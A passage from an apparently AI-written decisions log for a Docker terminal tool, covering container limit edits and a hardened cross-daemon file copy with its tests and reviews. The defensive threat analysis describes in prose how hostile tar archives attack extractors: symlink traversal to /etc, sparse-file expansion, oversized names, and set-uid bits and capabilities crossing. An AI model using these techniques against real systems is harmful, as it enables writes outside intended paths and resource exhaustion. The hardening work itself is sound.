memory is limited for the first time, EL19) and the compose warning, `y`, the arming delay.
The job's own "runs with the new values now" or "stored … at its next start" is decided from
the state it reads just before the request, not from the dialog's (EL19). Captured at 100 and 80 columns
(`docs/screens/109-…`, `110-…`); the form at 100 (`108-…`).

### EL9 — The engine method and the fake (D9)

- **Contradicted: the signature.** `UpdateContainer(ctx, id, spec) ([]string, error)`, not
  `error`: the daemon answers with warnings (a kernel without swap accounting accepts the swap
  and discards it, and says so only there). Dropping them would let the job claim more than the
  daemon did. The job shows them, escaped.
- **"The request body omits every unset field" cannot be literal.** The client library's
  `container.Resources` has no `omitempty`; every field is written, an unset one as `0`, `""` or
  `null`, which is the daemon's "leave" — and exactly what `docker update` sends (the
  cross-check compares the two). The engine test asserts that every field the spec does not name
  is zero on the wire, and that no field outside the update's set is ever non-zero.
- `checkUpdate` refuses before any request an empty ID, an empty spec, negative limits, swap or
  a process limit below `-1`, a retry limit without `on-failure`, an unknown policy, and a
  cpuset with anything but digits, `,` and `-`.
- **The fake follows the daemon's two stages, verified by status:** validation of the request's
  own values is 400 (the 6 MiB floor, swap ≥ memory and reservation ≤ memory *within the
  request*, a count with a quota or period in one request, the CPU range, the period range, the
  quota floor, the cpuset, the policy); the merge against stored values is 409 "Cannot update
  container <id>: …". A refused update changes nothing (tested for every rule). The fake now
  also stores the daemon's swap default at create (memory × 2), `AutoRemove` (refused with a
  restart policy at create, as the daemon does), and reports `Resources.Memory` as the stats
  limit.

### EL10 — `E` on Containers only (D10)

`E` is a `kindActions` entry, so `invokeOn`'s read-only and selection refusals, the Details
pane, the help and the footer come with it; `noMenu` keeps it out of the action menu, and
`oneOnly` gives the selection refusal the spec's words ("An edit acts on one container, and 2
are selected"). **Found:** the Containers footer is already cut before `e shell` at 140 columns;
`E`, last, is cut the same way (the rule written for Images: on a short line the newest hint
goes first). The help and the README always list it; a test checks the footer at 220 columns.

### EL11 — Opening the form reads the container (a GET)

The spec: "the form opens for that container and nothing is sent to the daemon". **Decided:**
read as "nothing that changes anything": `E` sends one inspect, so that the form shows the
daemon's values rather than a Details pane's possibly older ones (which would only make the
guard refuse). It is the desk's usual preparing state: a key pressed before the answer drops
it, and the form never appears (tested). Read-only mode and a selection send nothing at all.

### EL12 — Stricter than the daemon, on purpose

- A reservation above the memory limit is **accepted** by the daemon's update when the two are
  not in one request (verified), and refused at create. The form refuses it on the effective
  values — the field at fault focused — because a soft limit above the hard one means nothing.
- Shares are bounded at 262144 (the kernel's largest weight); the daemon passes larger values to
  the cgroup and fails there.
- Memory and the reservation at least 6 MiB; the CPU count at most the daemon's CPUs, when its
  `/info` said how many.
- The process limit below `-1` (the daemon stores `-5` as "no limit").

### EL13 — The job reads the container once more afterwards

After the update the job inspects the container and names every requested value the daemon now
reports otherwise ("the daemon reports memory plus swap as 1 GiB, not the 4 GiB asked for").
One GET; the job's claim is then the daemon's. If that read fails, the job says the stored
values were not checked rather than nothing.

### EL14 — Every daemon string is escaped once

The container's name, the compose project, the cpuset, the restart policy, the daemon's refusal
and its warnings are escaped where the plan composes them (`text`, `shownMessage`,
`RestartText`). A test seeds a name, a label and a policy with control sequences and checks the
plan, the screen and the job.

### EL15 — A restart policy the form cannot show is left alone

**Found in review of my own code:** a daemon reporting a policy outside the four would have been
shown as `[no]` and, on any other edit, sent as `no`. **Decided:** the field remembers how it
opened; untouched, the daemon's policy is kept (and named in a note, escaped); only choosing a
policy changes it.

### EL16 — The cross-check compares the two requests, not only the results

`fake-dockerd -update-log FILE` writes every update request's non-zero fields as one sorted line
(`fakeengine.UpdateSummary`). `scripts/cli-crosscheck.sh` updates one scratch container with
`docker update` and the twin with the desk's own path — `TestCrossCheckUpdate`, opt-in, under
the test guard and refusing a daemon that is not the fake — then compares the two lines field
by field and the two inspected results: memory, swap, shares, cpuset, process limit, restart
policy, and "no other field set". It also checks the CLI against the fake's refusals (memory
above swap, a count beside a quota, a policy with `--rm`) and `-1` for the process limit.

### EL17 — The form's layout

Labels of 12 cells, the hint line "An empty field leaves its value as it is …" on every screen,
the focused field's syntax below it, the error with the focus on its field, and the notes for
what is not editable (quota CPU, auto-remove, an unknown policy, "environment, command, ports
and mounts … a re-create"). Placeholders read `unset: no limit`, so a capture without colour
cannot be read as a typed value. The fields scroll with the focus on a short terminal.

### EL18 — Paused containers

The plan tests cover a running, a paused and a stopped container against the fake, and the
cross-check a created one; the paused case on a real daemon relies on moby's `UpdateResources`
on the paused task, as the design says. Not verified on the real daemon: the scratch containers
were never started, so nothing ran under a changed limit there.

### EL19 — An independent review, before calling it done

A reviewer given the diff and the spec, not this account of it, read every path. It found no
path to a mutation without `y`, in read-only mode, on a selection or on another container than
the one `E` was pressed on; no escaping gap or double escape; no overflow; nothing in the fake or
the script that can reach a real daemon. Its findings, and what was done:

- **A CPU count from 0.001 to 0.009 was accepted (bug).** The daemon makes the count a quota
  over a 100 ms period, so 0.001 is 100 µs — under the kernel's 1 ms floor; the daemon's own
  check is only the upper bound (it accepted 0.001 on the scratch container). A running
  container's update would fail at the runtime; a stopped one would store it and then fail to
  start. **Fixed:** at least 0.01, with that reason; tested.
- **No kill warning when memory is limited for the first time.** From no limit to 512 MiB is
  the steepest cut there is. **Fixed:** "has no memory limit now: if it uses more than …";
  tested.
- **The job's timing sentence came from the plan's state.** A container stopped between `y`
  and the job was said to "run with the new values now". **Fixed:** the plan has no success
  note; the job decides from the state it reads before the request; tested by stopping the
  container under the confirmation. A failed read-back is now said.
- **The quota rule refused a quota on a container with no CPU limit**, which the daemon
  accepts. Unreachable from the form (EL5), and **fixed** so that the later cut inherits the
  daemon's rule: a quota or period is refused beside a count only.
- **Kept, on purpose:** `t` and `p` units (no container limit needs them, and the CLI's are
  decimal-ambiguous); choosing `on-failure` with an empty retry limit on a container that had
  three sends "no limit" — the confirmation shows `on-failure, at most 3 retries -> on-failure`.
- **Test gaps closed:** a paused container stays paused after the job; ports, mounts, ID and
  name are unchanged by an update.

### EL20 — What was run

- `go vet ./...`, and `go test -p 1 ./...` with `TMPDIR=/tmp` (this session's own temporary
  directory gives unix-socket paths over the 108-byte limit, and one engine test expects
  `/tmp`): see docs/TESTING.md's usual note on `-p 1`.
- `scripts/cli-crosscheck.sh`: the update section's 16 checks pass with the rest of the script.
- `go test ./internal/e2e -run TestEditContainerLimits -update-screens`: the walk, and the three
  captures `108`–`110`; no other screen was rewritten.
- On the real daemon: the scratch containers of EL1's note, created, updated with the CLI and
  `curl`, inspected and removed — nothing else.
- **Found and not this round's:** at `HEAD`, before any of this change, a parallel `go test
  ./...` under a longer temporary directory fails `TestTagFormFitsTheMinimumTerminal`,
  `TestFilesCopyOutRefusesLocalPaths`, `TestCopySetFormScreens`,
  `TestCopySetFormScrollsALongMapping`, `TestAddedDaemonDownThenUp`,
  `TestAttentionCompactReadOnly` and `TestComposeDeclared`: layouts that depend on the socket
  path's length, and timing under load. They were not touched here.

### EL21 — What it does not do

No limit can be cleared except the process limit; a quota container's CPU cannot be changed;
no block-I/O, real-time CPU, `cpuset-mems`, swappiness, OOM or ulimit settings; no environment,
command, port, mount or network change (a re-create); no edit of a selection or from the action
menu; nothing written to a compose file, which may put the old values back on its next
re-create. Every design decision D1–D10 has its entry above (EL1–EL10).

### EL22 — Two corrections after a second read of the diff

Found while checking the finished task list against the code, after EL19:

- **The stale-value guard on the reservation printed the same text twice.** The guard already
  fired on any byte difference (`Shown != now`), so nothing was missed; but a change of a few
  bytes inside one rounding bucket read "memory reservation was 1.5 GiB, is now 1.5 GiB". It now
  matches the memory and swap lines: the display text first, and the exact byte counts when the
  two texts are equal (`plan.differences`).
- **The dialog's "applied now" was built from the snapshot's state**, which is read before the
  inspect the plan is built on. A container that stopped in between got the wrong sentence in
  the dialog (the job's was already right, from its own read). `UpdateContainer` now takes the
  state from the inspect document it is given.


## Round thirty-five — copying a path between daemons

The brief was the OpenSpec change `copy-file-between-daemons`: `C` in the Files view of a
container copies the highlighted path into a container on another connected daemon of the
session — one archive `GET` on the source, a rewriter in this desk's memory, one archive `PUT`
on the target — with no file here, no registry and no helper container. It was applied without
the owner in the loop ("where you would ask, decide and record"), with the instruction to test
and validate it as QA and security would, and that vulnerable code is not acceptable. FC1–FC15
restate the design's D1–D15 against the code, with what the code or a daemon contradicted;
FC16–FC27 are what was decided where the plan left room, each one a place where the design's
words and a safe implementation differ; FC28 is the review; FC29 what was run; FC30 what it does
not do and what is not known.

The real-daemon facts below were read on this machine's Docker 29.10.0 through the **read-only
engine only** — `HEAD` and `GET /containers/{id}/archive` on two containers that were already
there, the bytes passed through the rewriter and discarded, counts printed and no name or
content kept (`TestRealDaemonFileCopyReadOnly`). Nothing was created, changed or removed on
that daemon, and no upload has been sent to a real daemon (FC30).

### FC1 — The action is Files › `C`, on one highlighted path (D1)

As designed. `C` joins the Files key switch and is handled by `onFilesCopyRemoteKey`
(`internal/ui/filecopy.go`), not the generic action table: the view has no action rows. Its
refusals, each with its own sentence and each before any request: an image, read-only mode, a
marked set (with the count), nothing highlighted, the container's root, a path the container
deleted, and no second connected daemon (naming `M`). The footer shows `C copy to daemon` on a
container and hides it in read-only mode, beside `i`.

### FC2 — Three answers: daemon, container, path (D2)

As designed, with the reads in this order: the source's stat; the target container's inspect;
**the parent's stat; the destination's stat**. The inspect comes before the two target stats
because a `HEAD` answers 404 for a missing container and a missing path alike and carries no
message (verified on the fake and on Docker 29.10.0). The parent comes before the destination
so that the form's own refusal (D2, the spec's "missing parent" and "a parent that is a file")
needs no further read. One budget of 10 s covers the batch. The container list is one
`GET /containers/json` on the target, made when the daemon is chosen; the form opens with no
further request.

### FC3 — One direct stream; no file, no helper (D3)

As designed: `ExecuteFileCopy` (`internal/plan/filecopy_exec.go`) runs `transfer.Rebase` on its
own goroutine into an `io.Pipe` that is the body of `CopyToContainer`. Tested with `HOME`,
`TMPDIR` and the working directory watched, on success, failure and cancel, in the plan tests
and from the real binary.

### FC4 — The rewriter is `transfer.Rebase` (D4)

The signature is the design's. The rules are the design's **and stricter** in the places
FC16–FC19 name. It streams (a header is written before the next is read; `tw.Flush` after each
entry, so the entry is whole on the wire) — shown by a test whose input blocks after the first
file.

### FC5 — Rebase and merge; the PUT shape does not change (D5)

As designed: `CopyToContainer(id, dest, …)` is used unchanged (`path=parent(dest)`,
`noOverwriteDirNonDir=true`, no `copyUIDGID`), and the rewriter's entries are rooted at
`base(dest)`.

### FC6 — The typed word is the destination's base name (D6)

As designed. "Control character" is made precise as `plan.Typeable`: valid UTF-8 with no C0 or
C1 control, no DEL, and no character that draws nothing and reorders or hides text
(`escape.Reorders`: bidirectional overrides, zero-width characters, the BOM, line and paragraph
separators). A backslash and any printable non-ASCII letter are fine: the word is compared as
it is shown (`typedWord`). **Found:** the text input itself drops control characters as they
are typed or pasted, so `/srv/a\x07b` becomes `/srv/ab` before the form's check sees it — the
check is still there (a reordering character survives the input, and the plan checks again),
and the UI test uses U+202E.

### FC7 — Pin the source stat and recheck it before the stream (D7)

As designed, plus two comparisons the design did not list: the stat's **name** (the daemon
must answer for the path asked) and a symlink's **target**. The archive `GET` returns its own
stat in a header; that one is compared with the pin as well, since it is the stat of what is
about to be read.

### FC8 — The result check is a stat, and it says what it proves (D8)

As designed. A file's size is compared with the bytes sent (which are themselves held to the
confirmed size, FC19); a symlink's target is compared; a directory's type alone. The log says
"its contents were not read back" for a file and "a byte-by-byte match is not claimed" for a
directory.

### FC9 — No rollback (D9)

As designed. The cancelled note and every failure line say that the target keeps what it
accepted.

### FC10 — A marked plan and its own executor (D10)

As designed: `Plan.FileCopy`, `OpCopyFile`, `plan.ExecuteFileCopy`. `Plan.Runnable` now counts
three marks (image copy, file copy, remote delete): at most one may be set, each requires its
one step alone, and a stray step of any of the three makes any other plan unrunnable.
`plan.Execute` and `plan.ExecuteCopy` both refuse a file copy; `checkFileCopyPlan` re-validates
both keys, both container IDs (`^[0-9a-f]{12,64}$`), both paths (absolute, cleaned, no NUL, not
the root), the stat's name and type, the type pairing with what the destination held, and the
word.

### FC11 — Safety follows the existing gates (D11)

As designed, and layered: the key handler refuses read-only before the chooser; `livePlan`
blocks a file copy in read-only mode and when either member has left or disconnected
(`copyProblem`, now shared by both copies through `copyEnds`); `runCopyFile` checks again;
`ExecuteFileCopy` refuses if either engine is read-only before any request; and beneath all of
them the read-only engine and its HTTP hook refuse the `PUT`.

### FC12 — The job is recorded under the target, with the source in `From` (D12)

As designed; `jobs.StartOnPair` unchanged.

### FC13 — A fraction only when a size is known (D13)

As designed; tested by watching a running job of each kind.

### FC14 — The fake and the end-to-end test (D14)

As designed: no endpoint and no helper was added to the fake (task 5.3) — `HEAD`, `GET`,
`PUT`, `SeedFiles`, `ContainerFiles`, `ContainerFile`, `Uploads`, `FailNext`,
`ArchiveChunkDelay` and `RemoveContainer` were enough.

### FC15 — UI wiring (D15)

As designed, with these differences. `copyTargets` builds the daemon chooser's items for both
copies (the image copy's loop moved there; its text is unchanged). The container chooser is a
`dlgPicker` built from a `pickMsg`, which gained `verb` and `elsewhere`. `fileCopyIdent` is the
identity block. `runCopyFile` is `runCopyImage`'s shape.

### FC16 — Headers are rewritten, not passed on: no set-id bits, no ownership, no attributes

D4 says "keep the header's mode and modification time; ownership is the target's default
because `CopyToContainer` sends `CopyUIDGID: false`". That last clause is not what the daemon
does: without `copyUIDGID` it applies **the archive's own uid and gid**. Copy in gets "the
daemon's default" only because `transfer.Tar` writes uid and gid 0. A source daemon's archive
carries the source's owners — and its set-uid bits, and `security.capability` in PAX records.
Passed through, a set-uid file owned by an unprivileged user on the source would have to be
either left with a foreign uid or re-owned by root **with the set-uid bit kept**; and a file
capability would cross untouched.

**Decided:** `Rebase` writes every header anew: the new name, the type, **permission bits
only** (`0777`), the modification time, the size and the link target. Uid, gid, user names,
set-uid, set-gid and sticky bits, device numbers, extended attributes and every other PAX record
are not carried. That is exactly what `Tar` sends for copy in and what `Extract` applies for
copy out, so all three copies agree; and a copy can never make a file more privileged on the
target than its bytes. The confirmation, the help and the README say it. The cost is real — a
database directory arrives owned by root, as it does with `i` — and is named in FC30.

### FC17 — An entry's directory must have been sent first, and a name is sent once

D4 refuses "a name whose ancestor is a symlink this stream already wrote". That protects
against the archive's own links. It does not protect against the **target's**: Docker's
extractor creates a missing parent but walks through an existing one, so an archive that names
`assets/link/passwd` without ever listing `assets/link/` is written through whatever
`…/assets/link` already is in the target container — a symlink to `/etc`, for one. The design
lists this under risks as accepted for the destination path itself. For everything **beneath**
it, it need not be.

**Decided:** the top-level entry comes first, and every other entry's parent must be a
directory **this stream has already written**. Then every intermediate component of every
written path was sent as a directory entry, and the daemon — which is always sent
`noOverwriteDirNonDir` — refuses to put a directory where the target has a link or a file. A
name written twice is refused too (Docker would replace the first; a link-then-directory pair
under one name is the classic way round an ancestor check). Both are what a daemon's archive
of a path looks like anyway: verified on Docker 29.10.0 over six real trees, 19 to 508 entries
(FC29). What remains accepted is the design's own risk: the **destination path itself** and
the directories above it are resolved by the target daemon. Narrowed once more by FC21.

### FC18 — The rewriter's memory is bounded by the number of entries, not their names or data

The parent, link and duplicate rules need to remember what was written. **Decided:** a map
from a keyed 64-bit hash of each name (`hash/maphash`, a seed per copy) to one byte of kind —
about a dozen bytes an entry, whatever the names' length, and nothing of a file's contents. A
collision could at worst make the rewriter refuse a valid entry, or accept a hard link to a
name inside the tree that was not sent as a file; the seed is random per copy, so a source
cannot aim for one. The list of dropped entries is capped at 512 names with one line counting
the rest; the job logs at most 200 of them, so that a tree of sockets cannot push the job's
first lines — the two ends — out of its 500-line log. A name or a link target longer than
4096 bytes — no path on the target can be longer — is refused, and a refusal or a dropped
entry's line quotes at most 240 bytes of a name, with its length (FC31, finding 2). What is
left unbounded is the map itself: one small slot per entry sent, so a source that streams
empty files without end costs this machine a few dozen bytes for every 512 it sends, for as
long as the operator lets the job — whose entry count is on screen — run.

### FC19 — What arrives at the destination is what was confirmed, or nothing

The pre-stream stat (D7) says what the source daemon *claims* the path is. The archive is a
second answer from the same daemon, and nothing obliges the two to agree. **Decided:** the
executor pins the archive's top-level entry to the confirmation (`transfer.RebaseTop`, a `Top`
of kind, exact size and link target): a regular file of exactly the confirmed bytes, a
directory, or a symlink to exactly the confirmed target. Anything else is refused **before
its header is written**, so the destination is never replaced by a link, a file of another
size or a tree that nobody confirmed (FC31, finding 3, is how this came to be). A one-file
copy is then one entry of the confirmed size; a second entry is refused by FC17. Beneath
that, as defence in depth, the bytes read from the source for a one-file copy are capped at
the size plus 1 MiB of framing (`cappedReader`, the sum saturated), and the bytes sent are
compared with the confirmed size once more before the result stat. A directory has no size to
hold a stream to: for it the pin is the type, and the job reports what was sent.

### FC20 — The destination is stat-ed again before the stream

D7 rechecks the source only. But the confirmation also made a promise about the target:
"does not exist: it is created" or "a file already: it is replaced". Between the dialog and
the job something can appear there, and it would be replaced unannounced. **Decided:** the plan
records whether the destination existed and its type (`DestExists`, `DestMode`), and the job
stats it once more before the archive is asked for: a path that appeared, vanished or changed
type stops the copy with "the target changed". So does the destination's **parent**: the
upload is sent to `parent(dest)`, the confirmation required it to be a directory itself
(FC21), and one that has become a link since would take the upload where the dialog did not
say — and the result stat, going through the same link, would agree with it. Two more `HEAD`s
on the target; the spec's request set (one `GET`, one `PUT`, stats) holds. The window between
those `HEAD`s and the `PUT` remains: the daemon has no conditional upload.

### FC21 — A parent that is a symlink is refused

The spec refuses "a parent that is not a directory". The daemon's stat does not follow the last
component, so a parent that is a link to a directory is reported as a link. The daemon would
resolve it for the upload. **Decided:** it is refused, in the form and as a blocker, with the
sentence "the destination's parent must be a directory itself, not a link to one": the operator
names the real directory, and the copy is not written through a link of the target's. (Links
higher up the path are still the daemon's to resolve.)

### FC22 — Whose failure it is

**Found by the tests, twice.** When the target refuses the upload, the HTTP transport closes
the pipe with its own error, not the executor's; and when the target goes away, the executor
ends the stream's context to stop the source. In both cases the rewriter's error was a write
error or a cancellation, and the first version reported "the source … stopped". **Fixed:** the
pipe's writer marks every failed write as `errUploadEnded`, and a rewriter stopped by the
stream's own context after the upload returned is the upload's ending too. The order is then:
the operator's cancel; a refusal or read error of the source's archive; the target's error; and
a target that answered success before it had the archive whole (a failure, never a success).

### FC23 — A typed confirmation opened from a form had no input

`onPlan`'s form path opened the plan dialog without the input a `TierTyped` plan needs: copy
in, its only user until now, is `TierConfirm`. A typed plan arriving that way could not be
confirmed at all — it failed safe. **Fixed:** `dialog.armTyped`, called on both paths.

### FC24 — What the real binary showed at 80×24

The end-to-end run found two dialogs that did not fit, which the model-level test had not
(it checked the frame, and the text it looked for was above the cut):

- the destination form's three notes pushed its keys off the screen. The form now keeps the
  identity, the field, the refusal and the keys, and gives the notes the room that is left,
  whole or not at all;
- the confirmation's identity block is ten lines with two wrapped endpoints. It is never
  scrolled, so `fileCopyIdent` draws it more tightly when it would leave the prompt too little
  room: first `container:path` on one line each, then without the context's name. Both
  daemons' names and endpoints, both containers and both paths are there in full at every
  size (`TestCopyFileConfirmationFitsLongEndpoints`: the longest socket path a unix socket
  allows, at 80×24, 100×30 and 140×40).

Also: a chooser's note is now wrapped instead of cut (it names a path and an endpoint), and the
container chooser — whose rows are another daemon's — does not draw the focused daemon's line
above them (`pickElsewhere`).

### FC25 — The job's text

Title `copy file between daemons`, target `<dest> on <container>`. Every daemon string is
escaped where it is composed; an error that wraps a transport error goes through `visible`,
which shows what is still raw without doubling the backslashes of what is already text. The
source daemon's own message (`engine.Error.Msg`) is escaped whole. Tested with escape
sequences in a container's name, a path, an entry's name, a link target and both daemons'
errors (`noControl`).

### FC26 — What "the source is gone" can mean

The pre-stream stat's 404 cannot tell a removed path from a removed container (FC2). The job
says "no longer exists on <daemon>"; the form says "(or its container is gone)". The target
side has the inspect, and says "the container is gone" exactly.

### FC27 — Special sources and odd stats are not plans

A source that is a FIFO, a device or a socket, a stat whose name is not the path's base name, a
negative size, a container ID that is not one, a path with a NUL: each is a `NotApplicable`
with its sentence and no dialog. They are not blockers because there is nothing to show a
confirmation for.

### FC28 — The review

After the tasks were done the change was read again as a reviewer would, and a second,
independent read was made of the rewriter, the executor and the dialogs with the source
daemon, the target daemon and every name treated as hostile. What that found and what was
done about it is recorded in FC31.

### FC29 — What was run

- `go vet ./...` and `gofmt -l`: clean. `go test -p 1 -count=1 ./...` and `make test` (the
  same in parallel), both with `TMPDIR=/tmp` (this session's own temporary directory gives
  unix-socket paths over the 108-byte limit, and one engine test expects `/tmp`): all 30
  packages pass, before and after FC31's fixes. No failure, pre-existing or new, was seen in
  either run; the parallel-run failures round thirty-four names did not occur here.
- `go test -race -count=2 ./internal/transfer/ ./internal/plan/ -run
  'Rebase|FileCopy|CopyFileBetween|CappedReader'`: clean.
- `go test ./internal/e2e -run CopyFile -update-screens`: three sittings with the real binary
  on two fake daemons, and the eight captures `111`–`118`; no other screen was rewritten.
- `TestRealDaemonFileCopyReadOnly` against Docker 29.10.0, read-only, on `/etc`, `/usr/bin`
  and `/var` of two existing containers: every archive passed the rewriter (19 to 508 entries;
  one real hard link kept, its target renamed), and nothing but a name, a type, permission
  bits, a time and a link target came out.

### FC30 — What it does not do, and what is not known

- **Ownership does not cross** (FC16). A tree whose files must belong to a service's user is
  owned by root on the target until someone `chown`s it there. Carrying owners safely needs a
  decision per uid and a rule for set-id bits; it is its own change.
- **No upload has been sent to a real daemon.** The test guard refuses a read-write connection
  to anything but the fake, for every test. The source half is verified on a real daemon; the
  target half on the fake, whose `PUT` validates and applies an upload whole. So these are
  Docker's behaviour by its documentation and source, not by this round's observation: that the
  extractor applies entries as they arrive (the reason a cancel leaves a partial tree), that
  `noOverwriteDirNonDir` refuses a directory over a link, and that an upload without
  `copyUIDGID` applies the header's uid and gid.
- A source directory is not a snapshot; a running target container may see a tree half
  written; nothing is rolled back (the design's risks, unchanged).
- Volumes, a marked set, a move, a resumed stream, two containers of one daemon: not offered.
  The follow-on for volumes is the design's, unchanged.

### FC31 — The independent review: four defects, fixed

A second reader was given the code and the threat model, not the author's conclusions, and
was asked to break it with throwaway tests. It found no way for a name or a link to leave the
destination, no ownership, set-id bit or attribute crossing, no success claimed without an
agreeing upload and stat, no request in read-only mode, no start without the typed word, and
no stale answer opening a dialog. It **confirmed by running code** three defects a hostile
source daemon could use, and found a fourth by reading:

1. **A sparse entry went round the one-file size cap.** The cap counted bytes read from the
   source; Go's tar reader expands a sparse entry, so a 2.5 kB body declared as a terabyte was
   written to the target as a terabyte of zeros, and the job failed only afterwards.
   `TypeGNUSparse` had been accepted as a regular file. **Fixed:** an entry of that type, or
   with any `GNU.sparse.*` record, stops the copy before its header is written
   (`rebaser.plain`); a daemon's archive holds none.
2. **Names of a megabyte each** were kept in the dropped list (512 of them: gigabytes),
   logged, and quoted whole in refusals — a 4 MB error string. **Fixed:** a name or link
   target over 4096 bytes is refused, and nothing quotes more than 240 bytes of one (FC18).
3. **The first entry was not held to the confirmation before it was sent.** With an honest
   stat for a 4100-byte file, an archive holding a symlink, or a 9000-byte file, replaced an
   existing destination with it; the job reported the failure, but after the fact. That broke
   the rewriter's own rule that nothing failing a check reaches the target. **Fixed:**
   `RebaseTop` (FC19).
4. **The destination's parent was not read again before the stream** (by reading). **Fixed:**
   FC20.

And of its smaller notes: the cap's sum could overflow for a size near the largest
(saturated); a symlink's target was escaped but not clipped in the dialog and the log
(clipped where shown, compared whole); a typed path was escaped and then quoted with `%q`,
doubling its backslashes (quoted once); a cancel arriving after the upload had completed was
reported as a cancel mid-stream (it now says the upload had ended and the destination was not
checked). Left as they are, with the reason: a hard link's header carries the mode the source
gave it, which the source chose for the file anyway; the destination field trims surrounding
spaces, as copy in's does; and the map of FC18.

Each fix has its test: `TestRebaseRefusesSparseEntries`, `TestRebaseBoundsNames`,
`TestRebaseTopPinsTheFirstEntry`, `TestExecuteFileCopyDoesNotReplaceWithWhatWasNotConfirmed`,
the added cases of `TestExecuteFileCopyHostileArchive` and
`TestExecuteFileCopyTargetChangedFromTheDialog`, and `TestCappedReader`. After them the whole
suite was run again, and the read-only check against the real daemon repeated.

### FC32 — The destination form waits to be read

The form opens filled in with the source path, so an Enter typed ahead of it — meant for the
container chooser — would have submitted a path nobody looked at. It only reads, and the
typed confirmation follows; but the other pre-filled forms (shell, edit) ignore an Enter in
their first moments, and this one now does too (`TestCopyFileConfirmationMustBeReadFirst`).

### FC33 — The review after implementation

A second review read the finished code against the delta and the threat model, and ran the
suite (all packages green, `internal/e2e` 129 s, `internal/ui` 321 s; the known
`TestComposeDeclared` flake did not appear here and is unrelated). It found one defect and a
documentation gap.

**The defect: the dropped-entry total was the list's length.** `RebaseTop` appended an "and N
more …" line into `Tree.Skipped`, and the job used `len(Skipped)` as the number of dropped
entries. The list is capped at 512 names, so 600 dropped FIFOs were reported as 513, and the
"and N more" line counted the summary as an entry. **Fixed:** `Tree.Dropped` counts every
dropped entry; `Tree.Skipped` holds only the named ones, up to the bound; the job logs at most
200 by name and reports `Dropped` for the total and the remainder. `TestRebaseBoundsTheNamedDrops`
now asserts 512 named of 552 counted, and `TestExecuteFileCopyCountsEveryDrop` drives 600 FIFOs
through a plan and checks the log's three figures.

**The gap: the code did more than the delta said.** The destination and its parent are stat-ed
again before the stream (FC20); the archive's first entry is pinned to what was confirmed
(FC19); the rewriter refuses a child before its directory, a duplicate name, a sparse entry
and a name over 4096 bytes, and caps the named drops (FC17–FC19); an unsecured link is warned
about on either end; and a hard link is kept only when its target was already written. Only
`docs/DECISIONS.md` recorded them. **Fixed:** the delta now has requirements and scenarios for
the destination recheck, the first-entry pin, the archive shape, the dropped count and the
unsecured end; the hard-link sentence says "already written"; `design.md` D4, D6, D7 and D11
match the code. The scenario that said "no request has been sent" when choosing the destination
now says "no archive request", since the target's container list is the one read that step
needs. The typed word is now described as the base name "as the desk shows it", which is how
`typedWord` has always compared it.

The review also asked for a requirement-by-requirement walk in `docs/TESTING.md`; it is there,
with the two cases that cannot be tested through the form (a C0 control character, which the
input drops, and a focus change between the confirmation and the job, which closes the dialog)
and the reason each is covered by a unit test or by construction.

After the fixes, `go test ./...` passed every package except one run of `internal/e2e`, which
hit the documented `TestMouseClickAndWheel` flake (it passes alone, and the end-to-end package
passed on the next run). The file-copy end-to-end tests were green in every run.
